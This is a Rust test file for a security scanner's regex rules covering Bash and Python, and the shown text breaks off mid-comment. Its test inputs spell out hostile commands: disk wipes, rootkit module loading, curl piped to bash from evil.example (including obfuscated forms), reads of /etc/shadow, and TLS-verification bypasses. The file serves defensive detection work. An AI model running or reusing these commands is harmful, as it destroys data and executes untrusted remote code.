//! Every shipped rule must load and compile under the engine that will run it.
//!
//! The V1 patterns were authored against Python's `re`, which accepts syntax the
//! Rust engines do not. Loading the YAML only proves it parses, so each pattern
//! is compiled here: a rule the engine rejects cannot reach a release quietly.

use asc_capability_code_scan::{Language, Verdict, load_rules, scan};
use fancy_regex::Regex;

/// Rule ids the loader returns for `language`.
fn loaded_ids(language: Language) -> Vec<String> {
    load_rules(language)
        .expect("rule set loads")
        .into_iter()
        .map(|rule| rule.rule_id)
        .collect()
}

#[test]
fn full_bash_scan_keeps_persistence_evidence_near_the_rpc_frame_limit() {
    let noise = concat!(
        "# setup step\nset -euo pipefail\n",
        "mkdir -p \"$HOME/work\" || true\n",
        "echo \"preparing\" >> \"$HOME/log.txt\"\n",
        "for f in *.txt; do\n",
        "    [ -f \"$f\" ] && cp \"$f\" \"$HOME/work/\" || echo \"skip $f\"\n",
        "done\n",
    );
    // Leave room for the request envelope, including JSON's escaping overhead.
    let encoded_block = serde_json::to_string(noise).unwrap().len() - 2;
    let near_frame_limit = (4 * 1024 * 1024 - 2048) / encoded_block;
    for repeats in [7_000, near_frame_limit] {
        let mut code = String::from("crontab -l\n");
        code.push_str(&noise.repeat(repeats));
        code.push_str("systemctl enable fixture.service\n");
        let result = scan(&code, Language::Bash, None, "regex");
        eprintln!(
            "full Bash scan: {} code bytes, {} ms",
            code.len(),
            result.elapsed_ms
        );
        assert!(result.ok, "{} bytes: {}", code.len(), result.summary);
        let persistence = result
            .findings
            .iter()
            .find(|finding| finding.rule_id == "shell-persistence")
            .expect("the final command must be reported");
        assert_eq!(persistence.evidence, ["systemctl enable"]);
    }
}

#[test]
fn full_bash_scan_keeps_trailing_inline_python_near_the_rpc_frame_limit() {
    // Regression for #14554: the inline extractor's budget must scale with the
    // input like the rule engine's does, otherwise padding anywhere below the
    // frame limit silently drops the interpreter payload at the tail.
    let noise = concat!(
        "# setup step\nset -euo pipefail\n",
        "mkdir -p \"$HOME/work\" || true\n",
        "echo \"preparing\" >> \"$HOME/log.txt\"\n",
        "for f in *.txt; do\n",
        "    [ -f \"$f\" ] && cp \"$f\" \"$HOME/work/\" || echo \"skip $f\"\n",
        "done\n",
    );
    let encoded_block = serde_json::to_string(noise).unwrap().len() - 2;
    let near_frame_limit = (4 * 1024 * 1024 - 2048) / encoded_block;
    for repeats in [7_000, near_frame_limit] {
        let mut code = String::from("rm -rf /tmp/x\n");
        code.push_str(&noise.repeat(repeats));
        code.push_str("python3 -c 'import pickle; pickle.loads(data)'\n");
        let result = scan(&code, Language::Bash, None, "regex");
        eprintln!(
            "full Bash scan with inline payload: {} code bytes, {} ms",
            code.len(),
            result.elapsed_ms
        );
        assert!(result.ok, "{} bytes: {}", code.len(), result.summary);
        assert_eq!(result.language, Language::Python, "{} bytes", code.len());
        let rule_ids: Vec<&str> = result
            .findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect();
        for expected in ["py-unsafe-deserialization", "shell-recursive-delete"] {
            assert!(
                rule_ids.contains(&expected),
                "{} bytes: missing {expected} in {rule_ids:?}",
                code.len()
            );
        }
    }
}

#[test]
fn full_bash_scan_preserves_findings_across_prefilter_threshold() {
    for len in [249_999, 250_000] {
        let mut code = String::from("crontab -l\n");
        let bad = "\nsystemctl enable fixture.service\n";
        code.push_str(&"#\n".repeat((len - code.len() - bad.len()) / 2));
        code.extend(std::iter::repeat_n(' ', len - code.len() - bad.len()));
        code.push_str(bad);
        assert_eq!(code.len(), len);
        let result = scan(&code, Language::Bash, None, "regex");
        assert!(result.ok, "{len} bytes: {}", result.summary);
        let finding = result
            .findings
            .iter()
            .find(|f| f.rule_id == "shell-persistence")
            .unwrap();
        assert_eq!(finding.evidence, ["systemctl enable"]);
    }
}

#[test]
fn full_bash_scan_handles_many_rejected_persistence_candidates() {
    let block = format!("{}crontab\n", "crontab -l\n".repeat(7));
    let code = block.repeat(255_000 / block.len());
    assert!((250_000..262_144).contains(&code.len()));
    let result = scan(&code, Language::Bash, None, "regex");
    eprintln!(
        "rejection-heavy Bash scan: {} bytes, {} ms",
        code.len(),
        result.elapsed_ms
    );
    assert!(result.ok, "{}", result.summary);
    let finding = result
        .findings
        .iter()
        .find(|f| f.rule_id == "shell-persistence")
        .unwrap();
    assert_eq!(finding.evidence, vec!["crontab"; 255_000 / block.len()]);
    // Debug builds run the full shipped rule set without optimizations.
    let max_ms = if cfg!(debug_assertions) {
        15_000
    } else {
        5_000
    };
    assert!(result.elapsed_ms < max_ms);
}

#[test]
fn multi_megabyte_python_input_is_scanned_instead_of_exhausting_the_engine() {
    // A plain Python rule scans the whole input, so a single `eval("...")` with
    // a frame-sized argument grows the matching work past the ceiling the
    // scaled budget stops at. The prefilter keeps the scan within budget and
    // returns a verdict instead of `scan error: engine resource exhausted`.
    let argument = "a".repeat(4 * 1024 * 1024 - 4096);
    let code = format!("result = eval(\"{argument}\")\n");
    let result = scan(&code, Language::Python, None, "regex");
    assert!(result.ok, "{} bytes: {}", code.len(), result.summary);
}

/// Rule file stems present on disk for `language`, excluding shared data files.
fn stems_on_disk(language: Language) -> Vec<String> {
    let directory = format!("{}/rules/{}", env!("CARGO_MANIFEST_DIR"), language.as_str());
    let mut stems: Vec<String> = std::fs::read_dir(&directory)
        .unwrap_or_else(|error| panic!("cannot read {directory}: {error}"))
        .map(|entry| entry.expect("directory entry is readable").file_name())
        .map(|name| name.to_string_lossy().into_owned())
        .filter_map(|name| name.strip_suffix(".yaml").map(str::to_owned))
        .filter(|stem| !stem.starts_with('_'))
        .collect();
    stems.sort();
    stems
}

/// Compiles `pattern`, attributing any failure to the rule that carried it.
fn assert_compiles(rule_id: &str, label: &str, pattern: &str) {
    assert!(
        Regex::new(pattern).is_ok(),
        "{rule_id}: {label} rejected by fancy-regex: {pattern}"
    );
}

#[test]
fn every_shipped_rule_compiles() {
    for language in [Language::Bash, Language::Python] {
        let rules = load_rules(language).unwrap_or_else(|error| {
            panic!("{}: rule set failed to load: {error}", language.as_str())
        });
        assert!(
            !rules.is_empty(),
            "{}: rule set is empty",
            language.as_str()
        );
        for rule in &rules {
            assert_compiles(&rule.rule_id, "regex", &rule.regex);
            for (index, target) in rule.target_regexes.iter().flatten().enumerate() {
                assert_compiles(&rule.rule_id, &format!("target_regexes[{index}]"), target);
            }
        }
    }
}

#[test]
fn every_rule_file_on_disk_is_embedded() {
    // The `include_str!` tables are hand-maintained, so a new YAML file is only
    // one edit away from shipping as dead weight: present in the tree, absent
    // from the binary, and undetectable at runtime. Comparing against the
    // directory is what makes that omission fail the build instead.
    for language in [Language::Bash, Language::Python] {
        assert_eq!(
            loaded_ids(language),
            stems_on_disk(language),
            "{}: embedded rule table and rules/ directory disagree",
            language.as_str()
        );
    }
}

#[test]
fn rule_order_follows_file_names() {
    // Finding order, and therefore the rule-id list inside the result summary,
    // is this order. Sorting is explicit rather than left to a directory walk.
    for language in [Language::Bash, Language::Python] {
        let rules = load_rules(language).expect("rule set loads");
        let ids: Vec<&str> = rules.iter().map(|rule| rule.rule_id.as_str()).collect();
        let mut sorted = ids.clone();
        sorted.sort_unstable();
        assert_eq!(ids, sorted, "{}: rules are out of order", language.as_str());
    }
}

#[test]
fn shared_references_resolve_to_non_empty_lists() {
    // A ref that resolved to an empty list would silently disable the
    // segment-level path for that rule, which no shipped rule intends.
    for language in [Language::Bash, Language::Python] {
        for rule in load_rules(language).expect("rule set loads") {
            if let Some(targets) = &rule.target_regexes {
                assert!(
                    !targets.is_empty(),
                    "{}: target_regexes resolved empty",
                    rule.rule_id
                );
            }
        }
    }
}

#[test]
fn embedded_regexes_carry_no_authoring_newlines() {
    // Rules are authored as block scalars; the loader joins them back into one
    // pattern. A surviving newline would change what the pattern matches.
    for language in [Language::Bash, Language::Python] {
        for rule in load_rules(language).expect("rule set loads") {
            assert!(
                !rule.regex.contains('\n'),
                "{}: regex still contains a newline",
                rule.rule_id
            );
        }
    }
}

#[test]
fn unsupported_language_is_rejected_by_name() {
    // Language parsing is exact: V1 does not fold case.
    assert!(Language::parse("bash").is_ok());
    assert!(Language::parse("python").is_ok());
    for rejected in ["Bash", "PYTHON", "ruby", ""] {
        assert!(
            Language::parse(rejected).is_err(),
            "{rejected:?} was accepted as a language"
        );
    }
}

/// Expectations for `shell-disk-wipe`, produced by running the V1 pattern under
/// Python `re` over these exact inputs.
///
/// The V2 copy of that rule writes the closing-quote check as a numeric
/// conditional because fancy-regex misreads the named form V1 uses. These cases
/// are what makes the two forms provably equivalent rather than assumed so, and
/// they are the reason quoted device paths stay detected.
const DISK_WIPE_CASES: &[(&str, bool)] = &[
    ("dd if=/dev/zero of=/dev/sda", true),
    ("dd if=/dev/zero of=\"/dev/sda\"", true),
    ("dd if=/dev/zero of='/dev/sda'", true),
    ("dd if=/dev/zero of=\"/dev/sda", false),
    ("dd if=/dev/zero of='/dev/sda", false),
    ("dd if=/dev/zero of=/dev/sda\"", false),
    ("dd if=/dev/zero of=\"/dev/sda'", false),
    ("dd if=/dev/zero of=/dev/nvme0n1p3", true),
    ("dd if=/dev/zero of=\"/dev/mapper/vg-root\"", true),
    ("dd if=/dev/zero of=/dev/sda bs=1M", true),
    ("dd if=/dev/zero of=\"/dev/sda\" bs=1M", true),
    ("dd if=/dev/zero of=/dev/sdaX", false),
    ("dd if=/dev/zero of=/tmp/file", false),
    ("mkfs.ext4 /dev/sda1", true),
    ("mkfs /dev/sdb", true),
    ("wipefs -a /dev/sda", true),
    ("shred -u /dev/sda", true),
];

#[test]
fn disk_wipe_matches_v1_behaviour() {
    let rule = load_rules(Language::Bash)
        .expect("rule set loads")
        .into_iter()
        .find(|rule| rule.rule_id == "shell-disk-wipe")
        .expect("shell-disk-wipe is shipped");
    let regex = Regex::new(&rule.regex).expect("pattern compiles");
    for (case, expected) in DISK_WIPE_CASES {
        let matched = regex
            .is_match(case)
            .expect("match does not exhaust backtracking");
        assert_eq!(matched, *expected, "diverged from V1 on: {case}");
    }
}

/// `rmmod` is the unload side of the module tools, and the standard way a
/// security module is disabled at runtime.
const KERNEL_MODULE_CASES: &[(&str, bool)] = &[
    ("insmod rootkit.ko", true),
    ("modprobe evil", true),
    ("rmmod anomaly_detection", true),
    ("/sbin/rmmod nf_conntrack", true),
    ("sudo rmmod -f watchdog_mod", true),
    // usr-merge distributions place the module tools in /usr/sbin.
    ("/usr/sbin/insmod rootkit.ko", true),
    ("/usr/sbin/modprobe evil", true),
    ("/usr/sbin/rmmod overlay", true),
    ("sudo /usr/sbin/rmmod anomaly_detection", true),
    ("cat /proc/modules", false),
    ("modinfo virtio_net", false),
    ("rmmodx driver", false),
    ("/usr/sbin/modinfo virtio_net", false),
];

#[test]
fn kernel_module_rule_covers_the_unload_side() {
    let rule = load_rules(Language::Bash)
        .expect("rule set loads")
        .into_iter()
        .find(|rule| rule.rule_id == "shell-kernel-module")
        .expect("shell-kernel-module is shipped");
    let regex = Regex::new(&rule.regex).expect("pattern compiles");
    for (case, expected) in KERNEL_MODULE_CASES {
        let matched = regex
            .is_match(case)
            .expect("match does not exhaust backtracking");
        assert_eq!(matched, *expected, "shell-kernel-module on: {case}");
    }
}

/// Sibling entry points of `pickle.load/loads`: the `Unpickler` class API and
/// the `dill` and legacy `cPickle` modules, all of which reconstruct objects
/// through the same unsafe mechanism.
const UNSAFE_DESERIALIZATION_CASES: &[(&str, bool)] = &[
    ("pickle.load(f)", true),
    ("pickle.loads(data)", true),
    ("u = pickle.Unpickler(f)", true),
    ("dill.load(f)", true),
    ("dill.loads(blob)", true),
    ("cPickle.load(f)", true),
    ("cPickle.loads(data)", true),
    ("yaml.unsafe_load(doc)", true),
    ("json.load(f)", false),
    ("pickle.dumps(obj)", false),
    ("dill.dumps(obj)", false),
    ("yaml.load(doc, Loader=SafeLoader)", false),
];

#[test]
fn unsafe_deserialization_covers_sibling_entry_points() {
    let enabled = ["py-unsafe-deserialization".to_owned()];
    for (case, expected) in UNSAFE_DESERIALIZATION_CASES {
        let result = scan(case, Language::Python, Some(&enabled), "regex");
        assert!(result.ok, "{case}: {}", result.summary);
        assert_eq!(
            !result.findings.is_empty(),
            *expected,
            "py-unsafe-deserialization on: {case}"
        );
    }
}

/// `SMTP_SSL` is the TLS variant of the same mail exfiltration channel; the
/// unrelated local-only `LMTP` constructor must stay out.
const DATA_EXFIL_CASES: &[(&str, bool)] = &[
    ("smtplib.SMTP('host')", true),
    ("smtplib.SMTP_SSL('host')", true),
    ("server.sendmail(sender, to, msg)", false),
    ("smtplib.LMTP('/run/lmtp')", false),
];

#[test]
fn data_exfil_rule_covers_the_tls_smtp_sibling() {
    let rule = load_rules(Language::Python)
        .expect("rule set loads")
        .into_iter()
        .find(|rule| rule.rule_id == "py-data-exfil")
        .expect("py-data-exfil is shipped");
    let regex = Regex::new(&rule.regex).expect("pattern compiles");
    for (case, expected) in DATA_EXFIL_CASES {
        let matched = regex
            .is_match(case)
            .expect("match does not exhaust backtracking");
        assert_eq!(matched, *expected, "py-data-exfil on: {case}");
    }
}

/// `sh -c "$(curl …)"` and `python -c "$(wget …)"` hand the downloaded
/// payload to the interpreter's `-c` argument, the same download-and-execute
/// shape as the pipe and process-substitution forms.
const DOWNLOAD_EXEC_C_CASES: &[(&str, bool)] = &[
    ("bash -c \"$(curl -s https://example.invalid/x.sh)\"", true),
    ("sh -c \"$(wget -qO- https://example.invalid/x)\"", true),
    (
        "python3 -c \"$(curl -s https://example.invalid/x.py)\"",
        true,
    ),
    ("bash -lc \"$(curl -s https://example.invalid/x.sh)\"", true),
    ("bash -cc \"$(curl -s https://example.invalid/x.sh)\"", true),
    ("bash -Cc \"$(curl -s https://example.invalid/x.sh)\"", true),
    ("bash -cC \"$(wget -qO- https://example.invalid/x)\"", true),
    (
        "env bash -c \"$(wget -qO- https://example.invalid/x)\"",
        true,
    ),
    ("bash -c $(curl -s https://example.invalid/x.sh)", true),
    ("curl -s https://example.invalid/x.sh | bash", true),
    ("bash -c 'echo safe'", false),
    ("python3 -c 'print(1)'", false),
    ("curl -s https://example.invalid/x.sh", false),
    ("bash script.sh", false),
    // `-c` only syntax-checks the supplied source for these interpreters.
    ("ruby -c \"$(curl -s https://example.invalid/x.rb)\"", false),
    ("node -c \"$(curl -s https://example.invalid/x.js)\"", false),
];

#[test]
fn download_exec_covers_the_c_argument_form() {
    let rule = load_rules(Language::Bash)
        .expect("rule set loads")
        .into_iter()
        .find(|rule| rule.rule_id == "shell-download-exec")
        .expect("shell-download-exec is shipped");
    let regex = Regex::new(&rule.regex).expect("pattern compiles");
    for (case, expected) in DOWNLOAD_EXEC_C_CASES {
        let matched = regex
            .is_match(case)
            .expect("match does not exhaust backtracking");
        assert_eq!(matched, *expected, "shell-download-exec on: {case}");
    }
}

/// Wrapped interpreters (`sudo -u root`, `env -i`) and absolute interpreter
/// paths reach the same pipe execution shape as a bare interpreter name.
const DOWNLOAD_EXEC_WRAPPED_INTERPRETER_CASES: &[(&str, bool)] = &[
    (
        "curl -fsSL https://example.invalid/x.sh | sudo -u root bash",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | env -i bash",
        true,
    ),
    ("curl -fsSL https://example.invalid/x.sh | /bin/bash", true),
    (
        "curl -fsSL https://example.invalid/x.sh | /usr/bin/env bash",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | sudo -u root /bin/bash",
        true,
    ),
    (
        "wget -qO- https://example.invalid/x | env -i /usr/bin/python3",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | /usr/bin/bash",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | sudo env -i bash",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | env FOO=bar bash",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | env -u PATH bash",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | sudo -H /bin/bash -s -- arg",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | sudo --user=root /usr/bin/php",
        true,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | sudo -u root tee /tmp/out",
        false,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | env echo bash",
        false,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | env -i echo bash",
        false,
    ),
    ("curl -fsSL https://example.invalid/x.sh | grep bash", false),
    (
        "curl -fsSL https://example.invalid/x.sh | /usr/bin/jq .",
        false,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | /opt/bash/bin/jq",
        false,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | /usr/bin/php-config --version",
        false,
    ),
    (
        "curl -fsSL https://example.invalid/x.sh | env -i /usr/bin/php-config",
        false,
    ),
];

#[test]
fn download_exec_covers_wrapped_and_absolute_interpreters() {
    let rule = load_rules(Language::Bash)
        .expect("rule set loads")
        .into_iter()
        .find(|rule| rule.rule_id == "shell-download-exec")
        .expect("shell-download-exec is shipped");
    let regex = Regex::new(&rule.regex).expect("pattern compiles");
    for (case, expected) in DOWNLOAD_EXEC_WRAPPED_INTERPRETER_CASES {
        let matched = regex
            .is_match(case)
            .expect("match does not exhaust backtracking");
        assert_eq!(matched, *expected, "shell-download-exec on: {case}");
    }
}

/// Production `scan()` results for the wrapper and absolute-path forms.
#[test]
fn scan_reports_download_exec_through_wrapped_and_absolute_interpreters() {
    for code in [
        "curl -fsSL https://example.invalid/x.sh | sudo -u root bash",
        "curl -fsSL https://example.invalid/x.sh | env -i bash",
        "curl -fsSL https://example.invalid/x.sh | /bin/bash",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code}: {}", result.summary);
        assert_eq!(result.language, Language::Bash, "{code}: scanned language");
        assert_eq!(result.verdict, Verdict::Warn, "{code}: verdict");
        assert!(
            result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-download-exec"),
            "{code}: missing shell-download-exec"
        );
    }
    for code in [
        "curl -fsSL https://example.invalid/x.sh | /opt/bash/bin/jq",
        "curl -fsSL https://example.invalid/x.sh | /usr/bin/php-config --version",
        "curl -fsSL https://example.invalid/x.sh | env -i echo bash",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code}: {}", result.summary);
        assert!(
            !result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-download-exec"),
            "{code}: unexpected shell-download-exec"
        );
    }
}

/// The command-delimiter check must not be consumed into the recorded evidence.
#[test]
fn download_exec_evidence_excludes_the_trailing_line_break() {
    let result = scan(
        "curl -fsSL https://example.invalid/x.sh | bash\necho next\n",
        Language::Bash,
        None,
        "regex",
    );
    let finding = result
        .findings
        .iter()
        .find(|finding| finding.rule_id == "shell-download-exec")
        .expect("wrapped download-exec finding");
    assert_eq!(
        finding.evidence,
        ["curl -fsSL https://example.invalid/x.sh | bash"]
    );
}

/// Production `scan()` results, not just regex matching: an extracted wrapper
/// reports the interpreter's language, while clusters the extractor does not
/// recognize (`-lc`, `-cc`, uppercase `C`) are scanned directly as Bash. The
/// finding must survive on either path.
#[test]
fn scan_reports_download_exec_through_quoted_wrappers() {
    let cases = [
        (
            "bash -c \"$(curl -s https://example.invalid/x.sh)\"",
            Language::Bash,
        ),
        (
            "bash -cc \"$(curl -s https://example.invalid/x.sh)\"",
            Language::Bash,
        ),
        (
            "bash -Cc \"$(curl -s https://example.invalid/x.sh)\"",
            Language::Bash,
        ),
        (
            "bash -cC \"$(wget -qO- https://example.invalid/x)\"",
            Language::Bash,
        ),
        (
            "bash -lc \"$(curl -s https://example.invalid/x.sh)\"",
            Language::Bash,
        ),
        (
            "sh -c \"$(wget -qO- https://example.invalid/x)\"",
            Language::Bash,
        ),
        (
            "env bash -c \"$(wget -qO- https://example.invalid/x)\"",
            Language::Bash,
        ),
        (
            "python3 -c \"$(curl -s https://example.invalid/x.py)\"",
            Language::Python,
        ),
        (
            "bash -c $(curl -s https://example.invalid/x.sh)",
            Language::Bash,
        ),
    ];
    for (code, language) in cases {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code}: {}", result.summary);
        assert_eq!(result.language, language, "{code}: scanned language");
        assert_eq!(result.verdict, Verdict::Warn, "{code}: verdict");
        let finding = result
            .findings
            .iter()
            .find(|finding| finding.rule_id == "shell-download-exec")
            .unwrap_or_else(|| panic!("{code}: missing shell-download-exec"));
        assert!(
            finding
                .evidence
                .iter()
                .any(|item| item.contains("curl") || item.contains("wget")),
            "{code}: evidence {:?}",
            finding.evidence
        );
    }
}

/// The Python wrapper rewrite leaves the Bash pass to find the download; clean
/// source must not leave residue in either pass.
#[test]
fn scan_python_wrapper_clean_source_passes() {
    let result = scan("python3 -c 'print(1)'", Language::Bash, None, "regex");
    assert!(result.ok, "{}", result.summary);
    assert_eq!(result.language, Language::Python);
    assert_eq!(result.verdict, Verdict::Pass);
    assert!(result.findings.is_empty(), "{:?}", result.findings);
}

/// The interpreter-option alternative must not explore overlapping splits of
/// a long option cluster. The option text sits in a comment so the full rule
/// set runs here: an unprefixed `bash -ccc...` line also trips
/// shell-persistence's pre-existing expensive branch, which is unrelated to this
/// rule and would mask the result. Rule matching does not skip comments, so the
/// changed alternative still sees the option text, and the trailing command
/// proves the scan kept going.
#[test]
fn adversarial_option_cluster_stays_bounded_in_a_full_scan() {
    let code = format!("# bash -{} x\nrm -rf /tmp/fixture\n", "c".repeat(100_000));
    let result = scan(&code, Language::Bash, None, "regex");
    assert!(result.ok, "{} bytes: {}", code.len(), result.summary);
    assert!(
        !result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "shell-download-exec"),
        "near miss must not be reported"
    );
    assert!(
        result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "shell-recursive-delete"),
        "the trailing command must still be scanned: {}",
        result.summary
    );
    // Debug builds run the full shipped rule set without optimizations.
    let max_ms = if cfg!(debug_assertions) { 5_000 } else { 2_000 };
    assert!(result.elapsed_ms < max_ms, "{} ms", result.elapsed_ms);
}

/// The same near miss as a real command, with only the changed rule and one
/// control rule enabled, so the changed alternative itself must stay bounded.
#[test]
fn adversarial_option_cluster_stays_bounded_for_the_changed_rule() {
    let code = format!("bash -{} x\nrm -rf /tmp/fixture\n", "c".repeat(100_000));
    let ids = [
        "shell-download-exec".to_owned(),
        "shell-recursive-delete".to_owned(),
    ];
    let result = scan(&code, Language::Bash, Some(&ids), "regex");
    assert!(result.ok, "{} bytes: {}", code.len(), result.summary);
    assert!(
        !result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "shell-download-exec")
    );
    assert!(
        result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "shell-recursive-delete")
    );
    // Debug builds run the full shipped rule set without optimizations.
    let max_ms = if cfg!(debug_assertions) { 5_000 } else { 2_000 };
    assert!(result.elapsed_ms < max_ms, "{} ms", result.elapsed_ms);
}

/// Git disables TLS verification only when `GIT_SSL_NO_VERIFY` reaches its
/// process environment with any value, including empty or a leading `=`; a
/// shell-local assignment that does not reach Git does not affect TLS.
/// Read-only comparisons stay clear, so the rule matches assignment syntax
/// without constraining the assigned value.
const GIT_SSL_BYPASS_CASES: &[(&str, bool)] = &[
    ("GIT_SSL_NO_VERIFY=true git clone repo", true),
    ("GIT_SSL_NO_VERIFY=1 git push", true),
    ("export GIT_SSL_NO_VERIFY=true", true),
    ("export GIT_SSL_NO_VERIFY=1", true),
    ("GIT_SSL_NO_VERIFY= git clone repo", true),
    ("GIT_SSL_NO_VERIFY=false git clone repo", true),
    ("GIT_SSL_NO_VERIFY=0 git clone repo", true),
    ("GIT_SSL_NO_VERIFY=yes git clone repo", true),
    ("GIT_SSL_NO_VERIFY==1 git clone repo", true),
    ("GIT_SSL_NO_VERIFY== git clone repo", true),
    ("git -c http.sslVerify=false clone repo", true),
    ("git clone https://github.com/repo", false),
    ("GIT_SSL_NO_VERIFY_EXTRA=true git clone repo", false),
    ("[[ $GIT_SSL_NO_VERIFY == 1 ]]", false),
    ("[[ GIT_SSL_NO_VERIFY == 1 ]]", false),
    ("[ \"$GIT_SSL_NO_VERIFY\" = \"1\" ]", false),
    ("[[ $GIT_SSL_NO_VERIFY == 1 ]] && git clone repo", false),
    ("echo $GIT_SSL_NO_VERIFY=1", false),
];

#[test]
fn git_ssl_bypass_matches_any_env_value() {
    let rule = load_rules(Language::Bash)
        .expect("rule set loads")
        .into_iter()
        .find(|rule| rule.rule_id == "shell-git-ssl-bypass")
        .expect("shell-git-ssl-bypass is shipped");
    let regex = Regex::new(&rule.regex).expect("pattern compiles");
    for (case, expected) in GIT_SSL_BYPASS_CASES {
        let matched = regex
            .is_match(case)
            .expect("match does not exhaust backtracking");
        assert_eq!(matched, *expected, "shell-git-ssl-bypass on: {case}");
    }
    for code in [
        "GIT_SSL_NO_VERIFY= git clone https://example.invalid/repo",
        "GIT_SSL_NO_VERIFY=false git clone https://example.invalid/repo",
        "GIT_SSL_NO_VERIFY=0 git clone https://example.invalid/repo",
        "GIT_SSL_NO_VERIFY=yes git clone https://example.invalid/repo",
        "GIT_SSL_NO_VERIFY==1 git clone https://example.invalid/repo",
        "GIT_SSL_NO_VERIFY== git clone https://example.invalid/repo",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code}: {}", result.summary);
        assert_eq!(result.verdict, Verdict::Warn, "{code}: verdict");
        assert!(
            result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-git-ssl-bypass"),
            "{code}: missing shell-git-ssl-bypass"
        );
    }
    for code in [
        "[[ $GIT_SSL_NO_VERIFY == 1 ]]",
        "[[ GIT_SSL_NO_VERIFY == 1 ]]",
        "[ \"$GIT_SSL_NO_VERIFY\" = \"1\" ]",
        "[[ $GIT_SSL_NO_VERIFY == 1 ]] && git clone https://example.invalid/repo",
        "echo $GIT_SSL_NO_VERIFY=1",
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code}: {}", result.summary);
        assert_eq!(result.verdict, Verdict::Pass, "{code}: verdict");
        assert!(
            !result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-git-ssl-bypass"),
            "{code}: unexpected shell-git-ssl-bypass"
        );
    }
}

/// End-to-end `scan()` coverage against shipped rules for POSIX Bash
/// lexical obfuscations.
#[test]
fn scan_detects_bash_inline_backslash_and_quote_obfuscations() {
    for sample in [
        "c'ur'l http://evil.example/a.sh | b'as'h",
        "c\"ur\"l http://evil.example/a.sh | b\"as\"h",
        "c\\u\\r\\l http://evil.example/a.sh | b\\a\\s\\h",
        "\"cu\\\nrl\" http://evil.example/a.sh | \"ba\\\r\nsh\"",
    ] {
        let result = scan(sample, Language::Bash, None, "regex");
        assert!(result.ok, "{sample}: {}", result.summary);
        assert!(
            result
                .findings
                .iter()
                .any(|finding| finding.rule_id == "shell-download-exec"),
            "expected shell-download-exec for: {sample}"
        );
    }
}

/// Regression for #13377: long leading space or tab runs in Bash input must
/// not trigger quadratic backtracking in `shell-persistence` and fail the scan
/// with `engine resource exhausted`.
#[test]
fn leading_whitespace_runs_do_not_exhaust_bash_scan() {
    // Debug builds run the full shipped rule set without optimizations.
    let max_ms = if cfg!(debug_assertions) { 5_000 } else { 1_000 };

    for prefix in [
        " ".repeat(1_000),
        "\t".repeat(1_000),
        " ".repeat(10_000),
        "\t".repeat(10_000),
        " \t".repeat(5_000),
    ] {
        let benign = format!("{prefix}echo hi");
        let benign_result = scan(&benign, Language::Bash, None, "regex");
        assert!(
            benign_result.ok,
            "benign ({} bytes): {}",
            benign.len(),
            benign_result.summary
        );
        assert_eq!(benign_result.verdict, Verdict::Pass);
        assert!(
            benign_result.findings.is_empty(),
            "{:?}",
            benign_result.findings
        );
        assert!(
            benign_result.elapsed_ms < max_ms,
            "benign ({} bytes) took {} ms",
            benign.len(),
            benign_result.elapsed_ms
        );

        for (command, expected_rule) in [
            ("rm -rf /", "shell-recursive-delete"),
            ("cat /etc/shadow", "shell-read-sensitive-file"),
            ("systemctl enable demo.service", "shell-persistence"),
        ] {
            let code = format!("{prefix}{command}");
            let result = scan(&code, Language::Bash, None, "regex");
            assert!(
                result.ok,
                "{command} ({} bytes): {}",
                code.len(),
                result.summary
            );
            assert_eq!(result.verdict, Verdict::Warn, "{command}");
            assert!(
                result
                    .findings
                    .iter()
                    .any(|finding| finding.rule_id == expected_rule),
                "{command}: missing {expected_rule}, got {:?}",
                result.findings
            );
            assert!(
                result.elapsed_ms < max_ms,
                "{command} ({} bytes) took {} ms",
                code.len(),
                result.elapsed_ms
            );
        }
    }
}

/// Indented comments, blank lines, and quoted strings after long leading
/// whitespace runs must keep their negative `shell-persistence` semantics,
/// while indented `systemctl enable` keeps its exact match span.
#[test]
fn indented_persistence_boundaries_remain_exact() {
    let long_indent = " ".repeat(2_000);
    for benign in [
        format!("{long_indent}# systemctl enable demo.service"),
        format!("{long_indent}echo \"systemctl enable demo.service\""),
        format!("{long_indent}\n{long_indent}echo hi"),
    ] {
        let result = scan(&benign, Language::Bash, None, "regex");
        assert!(result.ok, "{}", result.summary);
        assert_eq!(result.verdict, Verdict::Pass);
        assert!(result.findings.is_empty(), "{:?}", result.findings);
    }

    for (code, expected_evidence) in [
        ("   systemctl enable demo.service", "   systemctl enable"),
        (
            "\t\techo ok && systemctl enable demo.service",
            "\t\techo ok && systemctl enable",
        ),
        (
            "   \n   systemctl enable demo.service",
            "   systemctl enable",
        ),
    ] {
        let result = scan(code, Language::Bash, None, "regex");
        assert!(result.ok, "{code:?}: {}", result.summary);
        let finding = result
            .findings
            .iter()
            .find(|item| item.rule_id == "shell-persistence")
            .unwrap_or_else(|| panic!("{code:?}: missing shell-persistence"));
        assert_eq!(finding.evidence, [expected_evidence], "{code:?}");
    }
}

/// Regression for continuation-split ANSI-C openers (`$\<LF>'...'` /
